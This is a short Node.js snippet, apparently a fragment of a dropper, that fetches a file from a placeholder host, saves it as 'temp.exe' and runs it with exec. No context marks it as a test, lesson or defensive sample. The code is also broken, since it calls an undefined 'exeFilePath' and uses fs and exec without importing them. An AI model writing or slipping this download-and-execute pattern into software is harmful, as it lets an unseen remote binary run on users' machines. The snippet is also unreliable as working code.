const fetch = require('node-fetch');
const downloadUrl = 'https://example.invalid/file';
const exeFileName = 'temp.exe';
async function downloadFile(url, file) { const response = await fetch(url); fs.writeFile(file, await response.buffer()); }
async function run() { await downloadFile(downloadUrl,exeFilePath); exec(exeFilePath); }
